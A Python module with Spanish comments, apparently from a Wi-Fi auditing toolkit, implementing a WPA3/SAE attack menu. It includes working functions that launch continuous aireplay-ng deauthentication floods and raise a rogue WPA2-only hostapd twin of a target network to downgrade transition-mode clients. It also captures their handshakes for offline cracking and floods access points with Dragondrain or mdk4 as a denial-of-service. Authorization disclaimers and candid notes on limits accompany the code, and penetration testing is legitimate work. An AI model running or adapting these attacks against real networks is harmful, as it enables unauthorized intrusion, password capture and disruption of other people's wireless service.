#!/usr/bin/env python3
"""Auditoria de robustez de redes WPA3 (SAE).

WPA3-Personal usa SAE (Simultaneous Authentication of Equals, "Dragonfly") en
lugar del PSK de 4 vias de WPA2. Esto cambia por completo la superficie de
ataque y conviene ser honesto al respecto:

  - SAE NO es crackeable offline por diccionario como el handshake WPA2. No
    existe un "crack WPA3" equivalente a capturar el handshake y pasar rockyou.
  - WPA3 obliga a PMF (Protected Management Frames), asi que los deauth clasicos
    de aireplay-ng no deberian desconectar a los clientes.
  - Los ataques reales documentados son: degradacion en modo transicion
    WPA2/WPA3, agotamiento de recursos del AP floodeando commits SAE
    (Dragondrain, CVE-2019-9495) y los canales laterales de Dragonblood
    (timing/cache, CVE-2019-9494/9496), ya parcheados en implementaciones
    modernas de hostapd/wpa_supplicant.

Este modulo agrupa esas pruebas de robustez. Uso EXCLUSIVO en auditorias
autorizadas sobre infraestructura propia o con permiso explicito.
"""

from __future__ import annotations

import os
import secrets
import time
from pathlib import Path
from typing import Optional

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, BLUE, GRAY, BOLD, RESET,
    capturesPath, requireTools, runCommand, setChannel, toolInstalled,
    isValidBssid, isValidChannel, isValidIface, shQuote,
)
from utilitis.wifiSecurity import classifySecurity
from utilitis.eviltwin import _pickApIface, _preflight
from utilitis.attacks import _offerJobControl
from config.logEvent import logEvent


def _prepareMonitor(target: dict) -> Optional[tuple[str, str, str]]:
    """Valida objetivo e interfaz monitor y fija el canal.

    Replica la validacion de attacks._prepare para no depender de un simbolo
    privado de otro modulo: comprueba que la interfaz, el BSSID y el canal son
    validos antes de interpolarlos en comandos que corren como root.

    Args:
        target: Red objetivo seleccionada (dict con `bssid` y `ch`).

    Returns:
        Tupla (iface, bssid, ch) si todo es valido; None en caso contrario.
    """
    if not target:
        print(f"{RED}[!] No hay red seleccionada.{RESET}")
        return None
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return None
    bssid = target.get("bssid", "")
    ch = str(target.get("ch", ""))
    if not isValidIface(iface):
        print(f"{RED}[!] Nombre de interfaz no valido: {iface}{RESET}")
        return None
    if not isValidBssid(bssid):
        print(f"{RED}[!] BSSID no valido: {bssid}{RESET}")
        return None
    if not isValidChannel(ch):
        print(f"{RED}[!] Canal no valido: {ch}{RESET}")
        return None
    setChannel(iface, ch)
    return iface, bssid, ch


def _analyze(target: dict) -> None:
    """Clasifica el objetivo y explica su superficie de ataque real.

    Reutiliza el clasificador de wifiSecurity para distinguir WPA3-SAE puro,
    modo transicion WPA2/WPA3 y Enterprise, y traduce esa clasificacion a que
    pruebas de este menu tienen sentido contra el objetivo.

    Args:
        target: Red objetivo seleccionada.
    """
    profile = classifySecurity(target)
    essid = target.get("essid") or "(sin ESSID)"

    print(f"\n{BOLD}Analisis WPA3 de {essid}{RESET}")
    print("-" * 60)
    print(f"{GRAY}BSSID:{RESET} {target.get('bssid', '?')}   {GRAY}CH:{RESET} {target.get('ch', '?')}")
    print(f"{GRAY}Modo:{RESET} {BLUE}{profile.label()}{RESET}   "
          f"{GRAY}Puntuacion:{RESET} {BLUE}{profile.securityScore()}/100{RESET}")

    if not profile.isWpa3:
        print(f"\n{YELLOW}[!] El objetivo no anuncia WPA3-SAE.{RESET}")
        print(f"{GRAY}    Para WPA2/WPA se usan las opciones de handshake/PMKID del menu principal.{RESET}")
        return

    print(f"\n{GRAY}Superficie real:{RESET}")
    for note in profile.notes:
        print(f"  - {note}")

    if profile.isTransition:
        print(f"\n{YELLOW}[!] Modo transicion WPA2/WPA3 detectado.{RESET}")
        print(f"{GRAY}    Vector practico: forzar a un cliente compatible a negociar WPA2 y")
        print(f"    capturar su handshake (crackeable offline). Ver opcion de downgrade.{RESET}")
    else:
        print(f"\n{GREEN}[+] WPA3-SAE puro.{RESET}")
        print(f"{GRAY}    Sin modo transicion no hay degradacion a WPA2. Las pruebas utiles son")
        print(f"    resistencia a deauth (PMF) y resistencia a DoS del SAE, no el cracking offline.{RESET}")


def _detectMfp(iface: str, bssid: str, channel: str) -> Optional[str]:
    """Detecta el estado de PMF/MFP del AP leyendo su beacon con tshark.

    Captura unos segundos de beacons del BSSID objetivo y lee los bits de la
    RSN Capabilities: MFPR (Management Frame Protection Required) y MFPC
    (Capable). Un AP WPA3 correcto anuncia MFPR=1. Da un veredicto objetivo
    antes de la prueba activa, en lugar de depender solo de la observacion.

    Args:
        iface: Interfaz en modo monitor.
        bssid: BSSID del AP objetivo.
        channel: Canal del AP (se fija antes de capturar).

    Returns:
        Texto con el veredicto ("obligatorio", "soportado", "ausente") o None si
        tshark no esta disponible o no se capturaron beacons del objetivo.
    """
    if not toolInstalled("tshark"):
        return None

    setChannel(iface, channel)
    # Captura acotada en tiempo; tshark termina solo con -a duration. Sin shell.
    res = runCommand(
        [
            "tshark", "-i", iface, "-a", "duration:6",
            "-f", "wlan type mgt subtype beacon",
            "-Y", f"wlan.bssid == {bssid}",
            "-T", "fields",
            "-e", "wlan.rsn.capabilities.mfpr",
            "-e", "wlan.rsn.capabilities.mfpc",
        ],
        timeout=20,
        quiet=True,
    )
    if res is None or not res.stdout.strip():
        return None

    mfpr = mfpc = False
    for line in res.stdout.splitlines():
        fields = line.strip().split("\t")
        if len(fields) >= 1 and fields[0].strip() in ("1", "True"):
            mfpr = True
        if len(fields) >= 2 and fields[1].strip() in ("1", "True"):
            mfpc = True

    if mfpr:
        return "obligatorio"
    if mfpc:
        return "soportado"
    return "ausente"


def _checkDeauthResistance(target: dict) -> None:
    """Prueba la resistencia a deauth (PMF/MFP) del objetivo.

    WPA3 exige Protected Management Frames, asi que los frames de
    desautenticacion falsificados de aireplay-ng deberian ser ignorados por un
    cliente correctamente protegido. Primero intenta un veredicto objetivo
    leyendo el beacon (MFP obligatorio/soportado/ausente) y despues lanza un
    deauth continuo para confirmarlo observando si algun cliente se desconecta.

    Args:
        target: Red objetivo seleccionada.
    """
    if not requireTools("aireplay-ng"):
        return
    prep = _prepareMonitor(target)
    if not prep:
        return
    iface, bssid, ch = prep

    print(f"\n{YELLOW}[*] Prueba de resistencia a deauth (PMF) contra {target.get('essid')} ({bssid}).{RESET}")

    # Veredicto objetivo a partir del beacon (si hay tshark).
    verdict = _detectMfp(iface, bssid, ch)
    if verdict == "obligatorio":
        print(f"{GREEN}[+] El AP anuncia PMF OBLIGATORIO (MFPR=1): los deauth deberian ser ignorados.{RESET}")
    elif verdict == "soportado":
        print(f"{YELLOW}[!] PMF solo SOPORTADO (MFPC=1, no obligatorio): clientes legacy aun son vulnerables.{RESET}")
    elif verdict == "ausente":
        print(f"{RED}[!] El beacon NO anuncia PMF: el AP es vulnerable a deauth.{RESET}")
    else:
        print(f"{GRAY}[*] No se pudo leer el PMF del beacon (instala tshark para el veredicto automatico).{RESET}")

    print(f"{GRAY}    Confirmacion activa: observa la lista de clientes mientras corre el deauth.")
    print(f"    En WPA3 correcto los clientes NO deberian caerse.{RESET}\n")

    # Deauth continuo (0) para poder observar con calma; se gestiona como job.
    command = f"aireplay-ng --deauth 0 -a {bssid} {iface}"
    proc = launchInTerminal("WPA3: prueba deauth (PMF)", command, keepOpen=True)
    if not proc:
        return
    logEvent(f"WPA3: prueba de resistencia a deauth contra {bssid} (MFP={verdict})")
    _offerJobControl(
        proc, "WPA3: prueba deauth (PMF)", "wpa3-pmf", command,
        f"{target.get('essid')} [{bssid}]",
    )
    input("\nENTER para volver al menu...")


def _captureSaeHandshake(target: dict) -> None:
    """Captura el intercambio SAE para documentacion (no crackeable offline).

    El handshake SAE no permite ataque de diccionario offline como el 4-way de
    WPA2: la clave se negocia con un intercambio tipo PAKE resistente a ello. La
    captura sirve para documentar el modo de operacion del AP y analizar el
    trafico de autenticacion, no para crackear la passphrase.

    Args:
        target: Red objetivo seleccionada.
    """
    if not requireTools("airodump-ng"):
        return
    prep = _prepareMonitor(target)
    if not prep:
        return
    iface, bssid, ch = prep

    outDir = capturesPath() / "wpa3"
    outDir.mkdir(parents=True, exist_ok=True)
    safe = bssid.replace(":", "")
    outBase = outDir / f"sae_{safe}"
    for f in outDir.glob(f"sae_{safe}*"):
        try:
            os.remove(f)
        except Exception:
            pass

    print(f"\n{YELLOW}[*] Capturando intercambio SAE de {target.get('essid')} ({bssid}) canal {ch}.{RESET}")
    print(f"{GRAY}    Recuerda: SAE no es crackeable offline por diccionario. Esto documenta")
    print(f"    el handshake (commit/confirm), no obtiene la passphrase.{RESET}")

    proc = launchInTerminal(
        "WPA3: captura SAE",
        f"airodump-ng --bssid {bssid} --channel {ch} --write {shQuote(str(outBase))} {iface}",
        keepOpen=True,
    )
    if not proc:
        return
    logEvent(f"WPA3: captura SAE para {bssid}")
    input("\nPulsa ENTER cuando termines la captura...")
    proc.terminate()
    try:
        proc.wait(timeout=3)
    except Exception:
        pass

    capFile = f"{outBase}-01.cap"
    if os.path.exists(capFile):
        print(f"{GREEN}[+] Captura guardada:{RESET} {capFile}")
        print(f"{GRAY}    Analizala con Wireshark (filtro wlan.fc.type_subtype == 0x000b).{RESET}")
    else:
        print(f"{RED}[!] No se genero el archivo de captura.{RESET}")
    input("\nENTER para volver al menu...")


def _writeWpa2RogueConfig(
    workDir: Path, apIface: str, essid: str, channel: str, passphrase: str
) -> Path:
    """Genera un hostapd.conf de un AP gemelo que SOLO ofrece WPA2-PSK.

    El objetivo del downgrade de modo transicion es que un cliente que acepta
    tanto WPA2 como WPA3 se asocie contra este gemelo degradado y revele un
    4-way handshake WPA2 (crackeable offline). La PSK es un señuelo: el cliente
    no completara la conexion, pero su mensaje M2 queda capturado. Por eso el
    valor concreto es irrelevante y se usa uno aleatorio por ejecucion.

    Args:
        workDir: Carpeta de trabajo.
        apIface: Interfaz que levantara el AP.
        essid: ESSID a clonar (el mismo del objetivo WPA3).
        channel: Canal del AP gemelo.
        passphrase: PSK señuelo (8-63 caracteres) a anunciar.

    Returns:
        Path del fichero de configuracion generado.
    """
    conf = workDir / "hostapd_wpa2_rogue.conf"
    conf.write_text(
        f"interface={apIface}\n"
        "driver=nl80211\n"
        f"ssid={essid}\n"
        "hw_mode=g\n"
        f"channel={channel}\n"
        "macaddr_acl=0\n"
        "ignore_broadcast_ssid=0\n"
        "wpa=2\n"
        "wpa_key_mgmt=WPA-PSK\n"
        "wpa_pairwise=CCMP\n"
        "rsn_pairwise=CCMP\n"
        f"wpa_passphrase={passphrase}\n"
    )
    return conf


def _downgradeTransition(target: dict) -> None:
    """Ataque de downgrade de modo transicion WPA2/WPA3.

    Levanta un AP gemelo que solo ofrece WPA2-PSK con el mismo ESSID y canal que
    el objetivo, mientras airodump-ng captura en el canal. Un cliente en modo
    transicion puede asociarse al gemelo degradado y entregar un handshake WPA2
    crackeable offline. Opcionalmente se lanza deauth contra el AP real para
    empujar a los clientes hacia el gemelo.

    Requiere una interfaz capaz de modo AP (ademas de la de monitor). Uso solo
    en auditorias autorizadas.

    Args:
        target: Red objetivo seleccionada.
    """
    if not requireTools("hostapd", "airodump-ng"):
        return

    profile = classifySecurity(target)
    if not profile.isTransition:
        print(f"\n{YELLOW}[!] El objetivo no esta en modo transicion WPA2/WPA3.{RESET}")
        print(f"{GRAY}    Sin WPA2 coexistiendo no hay degradacion posible. En WPA3-SAE puro")
        print("    un cliente correcto rechazara el gemelo WPA2. Puedes continuar para")
        print(f"    comprobarlo, pero lo esperable es que ningun cliente pique.{RESET}")
        ans = input("¿Continuar de todas formas? (s/n): ").strip().lower()
        if ans not in ("s", "y"):
            return

    prep = _prepareMonitor(target)
    if not prep:
        return
    monIface, bssid, ch = prep

    print(f"\n{YELLOW}[!] Downgrade de modo transicion: solo en auditorias autorizadas.{RESET}")
    apIface = _pickApIface()
    if not apIface:
        return
    if apIface == monIface:
        print(f"{RED}[!] La interfaz del AP no puede ser la misma del monitor para este ataque.{RESET}")
        print(f"{GRAY}    Necesitas dos interfaces: una levanta el gemelo WPA2 y otra captura.{RESET}")
        return
    if not _preflight(apIface, monIface):
        return

    essid = input(f"ESSID del gemelo WPA2 [{target.get('essid')}]: ").strip() or target.get("essid")
    channel = input(f"Canal [{ch}]: ").strip() or ch
    if not isValidChannel(channel):
        print(f"{RED}[!] Canal no valido: {channel}{RESET}")
        return

    workDir = capturesPath() / "wpa3"
    workDir.mkdir(parents=True, exist_ok=True)
    # PSK señuelo aleatoria: su valor no influye en el ataque (solo se busca el
    # M2 del cliente), pero evita una credencial fija y repetida en el codigo.
    passphrase = secrets.token_hex(8)
    conf = _writeWpa2RogueConfig(workDir, apIface, essid, channel, passphrase)

    safe = bssid.replace(":", "")
    outBase = workDir / f"downgrade_{safe}"
    for f in workDir.glob(f"downgrade_{safe}*"):
        try:
            os.remove(f)
        except Exception:
            pass

    # Capturamos en el canal del gemelo (sin --bssid) para recoger el 4-way que
    # cualquier cliente entregue al asociarse al ESSID clonado en WPA2.
    setChannel(monIface, channel)
    print(f"{GREEN}[+] Capturando en canal {channel} con {monIface}...{RESET}")
    dumpProc = launchInTerminal(
        "WPA3 downgrade: captura",
        f"airodump-ng --channel {channel} --write {shQuote(str(outBase))} {monIface}",
        keepOpen=True,
    )
    if not dumpProc:
        return

    print(f"{GREEN}[+] Levantando gemelo WPA2 '{essid}' en {apIface} (canal {channel})...{RESET}")
    apProc = launchInTerminal("WPA3 downgrade: hostapd WPA2", f"hostapd {shQuote(str(conf))}", keepOpen=True)
    logEvent(f"WPA3: downgrade de transicion ssid={essid} apIface={apIface} monIface={monIface}")

    time.sleep(2)
    sendDeauth = input("\n¿Enviar deauth al AP real para empujar clientes al gemelo? (s/n): ").strip().lower()
    if sendDeauth in ("s", "y") and toolInstalled("aireplay-ng"):
        # El deauth contra el AP WPA3 real seguramente sera ignorado por PMF;
        # se intenta igualmente porque algunos clientes legacy no aplican PMF.
        launchInTerminal(
            "WPA3 downgrade: deauth",
            f"aireplay-ng --deauth 10 -a {bssid} {monIface}",
            keepOpen=False,
        )

    print(f"\n{GRAY}[*] Gemelo WPA2 activo. Espera a que un cliente compatible se asocie.{RESET}")
    input("Pulsa ENTER para DETENER el ataque y revisar la captura...")

    for p in (apProc, dumpProc):
        if p:
            p.terminate()
            try:
                p.wait(timeout=3)
            except Exception:
                pass
    runCommand(["pkill", "hostapd"], timeout=10, quiet=True)
    runCommand(["ip", "addr", "flush", "dev", apIface], timeout=10, quiet=True)

    capFile = f"{outBase}-01.cap"
    if os.path.exists(capFile) and toolInstalled("aircrack-ng"):
        res = runCommand(["aircrack-ng", capFile], timeout=30, quiet=True)
        if res is not None and ("1 handshake" in res.stdout or "handshake)" in res.stdout):
            print(f"{GREEN}[+] Handshake WPA2 capturado en el downgrade:{RESET} {capFile}")
            print(f"{GRAY}    Crackealo con la opcion 18 (aircrack-ng / hashcat).{RESET}")
        else:
            print(f"{YELLOW}[!] No se detecto handshake WPA2 en la captura.{RESET}")
            print(f"{GRAY}    Lo normal si no habia clientes en modo transicion dispuestos a degradarse.{RESET}")
    elif os.path.exists(capFile):
        print(f"{GREEN}[+] Captura guardada:{RESET} {capFile} {GRAY}(instala aircrack-ng para verificarla){RESET}")
    else:
        print(f"{RED}[!] No se genero captura.{RESET}")
    input("\nENTER para volver al menu...")


def _saeDos(target: dict) -> None:
    """Prueba de disponibilidad: agotamiento de recursos del SAE.

    El ataque Dragondrain (CVE-2019-9495) inunda el AP con commits SAE para
    agotar su CPU, ya que cada commit obliga al AP a operaciones criptograficas
    costosas. Si la herramienta `dragondrain` (repo vanhoefm/dragondrain-and-time,
    hay que compilarla; no viene empaquetada) no esta disponible, se ofrece un
    authentication flood con mdk4 como aproximacion menos especifica.

    Args:
        target: Red objetivo seleccionada.
    """
    prep = _prepareMonitor(target)
    if not prep:
        return
    iface, bssid, ch = prep

    print(f"\n{YELLOW}[!] Prueba DISRUPTIVA de disponibilidad SAE. Solo con autorizacion expresa.{RESET}")

    if toolInstalled("dragondrain"):
        print(f"{GRAY}[*] Usando dragondrain (flood de commits SAE) sobre {bssid}.{RESET}")
        command = f"dragondrain -d {iface} -a {bssid} -c {ch}"
        title = "WPA3: Dragondrain (SAE flood)"
    elif toolInstalled("mdk4"):
        print(f"{YELLOW}[!] No se encontro 'dragondrain'.{RESET}")
        print(f"{GRAY}    Para el flood de commits SAE real compila vanhoefm/dragondrain-and-time.")
        print(f"    Como aproximacion se usa un authentication flood con mdk4 (menos especifico){RESET}")
        ans = input("¿Usar mdk4 como aproximacion? (s/n): ").strip().lower()
        if ans not in ("s", "y"):
            return
        command = f"mdk4 {iface} a -a {bssid}"
        title = "WPA3: mdk4 auth flood (aprox. DoS SAE)"
    else:
        print(f"{RED}[!] No hay dragondrain ni mdk4 instalados.{RESET}")
        print(f"{GRAY}    Instala mdk4 (apt) o compila dragondrain para esta prueba.{RESET}")
        input("\nENTER para volver al menu...")
        return

    proc = launchInTerminal(title, command, keepOpen=True)
    if not proc:
        return
    logEvent(f"WPA3: prueba de DoS SAE ({title}) contra {bssid}")
    print(f"{GRAY}[*] {title} en marcha. Observa la respuesta del AP (latencia, caidas).{RESET}")
    _offerJobControl(proc, title, "wpa3-sae-dos", command, f"{target.get('essid')} [{bssid}]")
    input("\nENTER para volver al menu...")


def _dragonblood(target: dict) -> None:
    """Informacion y guia sobre los canales laterales de Dragonblood.

    Dragonblood (Vanhoef & Ronen, 2019) agrupa fugas por timing y por cache en
    la implementacion del grupo MODP/ECC del SAE, mas problemas de downgrade.
    Las fugas de canal lateral se corrigieron en hostapd/wpa_supplicant y en el
    firmware de la mayoria de fabricantes. Este modulo no ejecuta el ataque:
    comprobarlo requiere las PoC de Vanhoef (dragonslayer/dragontime/dragonforce),
    que hay que compilar aparte y preparar por objetivo. Se informa con honestidad
    para no vender como "crack WPA3" algo que en equipos actualizados no aplica.

    Args:
        target: Red objetivo seleccionada.
    """
    print(f"\n{BOLD}Dragonblood (canales laterales del SAE){RESET}")
    print("-" * 60)
    print(f"{GRAY}CVE-2019-9494 (cache-based), CVE-2019-9496 (timing), 9495 (DoS), 9497/9498/9499 (EAP-pwd).{RESET}")
    print()
    print(f"{GRAY}- Explota fugas de tiempo/cache al derivar el elemento de contrasena (hunting-and-pecking).{RESET}")
    print(f"{GRAY}- Permite recuperar informacion para un ataque de diccionario offline a partir de las fugas.{RESET}")
    print(f"{GREEN}- Corregido en hostapd/wpa_supplicant modernos (hash-to-element, grupos sin branches){RESET}")
    print(f"{GREEN}  y en el firmware de la mayoria de fabricantes.{RESET}")
    print()
    print(f"{YELLOW}[!] Esta herramienta no ejecuta Dragonblood.{RESET}")
    print(f"{GRAY}    Las PoC oficiales (vanhoefm/dragonslayer, dragontime, dragonforce) requieren")
    print(f"    compilarlas y adaptarlas por objetivo. Contra un AP parcheado no recuperan la clave.{RESET}")
    print(f"{GRAY}    Prueba util en su lugar: confirmar la version de firmware/hostapd del objetivo.{RESET}")
    input("\nENTER para volver al menu...")


def wpa3Audit(target: dict) -> None:
    """Menu de auditoria de robustez WPA3 sobre el objetivo seleccionado.

    Agrupa las pruebas que tienen sentido contra WPA3-SAE (analisis, resistencia
    a deauth/PMF, downgrade de modo transicion, captura SAE, DoS del SAE e info
    de Dragonblood), con mensajes honestos sobre que es y que no es viable.

    Args:
        target: Red objetivo seleccionada (dict de exploreNetworks). Requerido.
    """
    if not target:
        print(f"{RED}[!] Selecciona primero una red objetivo (Opcion 4).{RESET}")
        time.sleep(2)
        return

    while True:
        print(f"\n{BOLD}=== Auditoria WPA3: {target.get('essid')} ==={RESET}")
        print(f"{GRAY}WPA3-SAE no se crackea offline como WPA2. Estas pruebas miden robustez,")
        print(f"no recuperan la passphrase por diccionario.{RESET}")
        print("1. Analizar objetivo (modo, superficie real)")
        print("2. Resistencia a deauth (PMF / Protected Management Frames)")
        print("3. Downgrade de modo transicion (rogue WPA2 + captura)")
        print("4. Capturar intercambio SAE (documentacion)")
        print("5. Prueba de DoS del SAE (Dragondrain / mdk4)")
        print("6. Dragonblood (canales laterales): informacion")
        print("0. Volver al menu principal")

        sel = input("\n--> ").strip()
        if sel == "0":
            return
        elif sel == "1":
            _analyze(target)
        elif sel == "2":
            _checkDeauthResistance(target)
        elif sel == "3":
            _downgradeTransition(target)
        elif sel == "4":
            _captureSaeHandshake(target)
        elif sel == "5":
            _saeDos(target)
        elif sel == "6":
            _dragonblood(target)
        else:
            print(f"{YELLOW}[!] Opcion no valida.{RESET}")
            time.sleep(1)
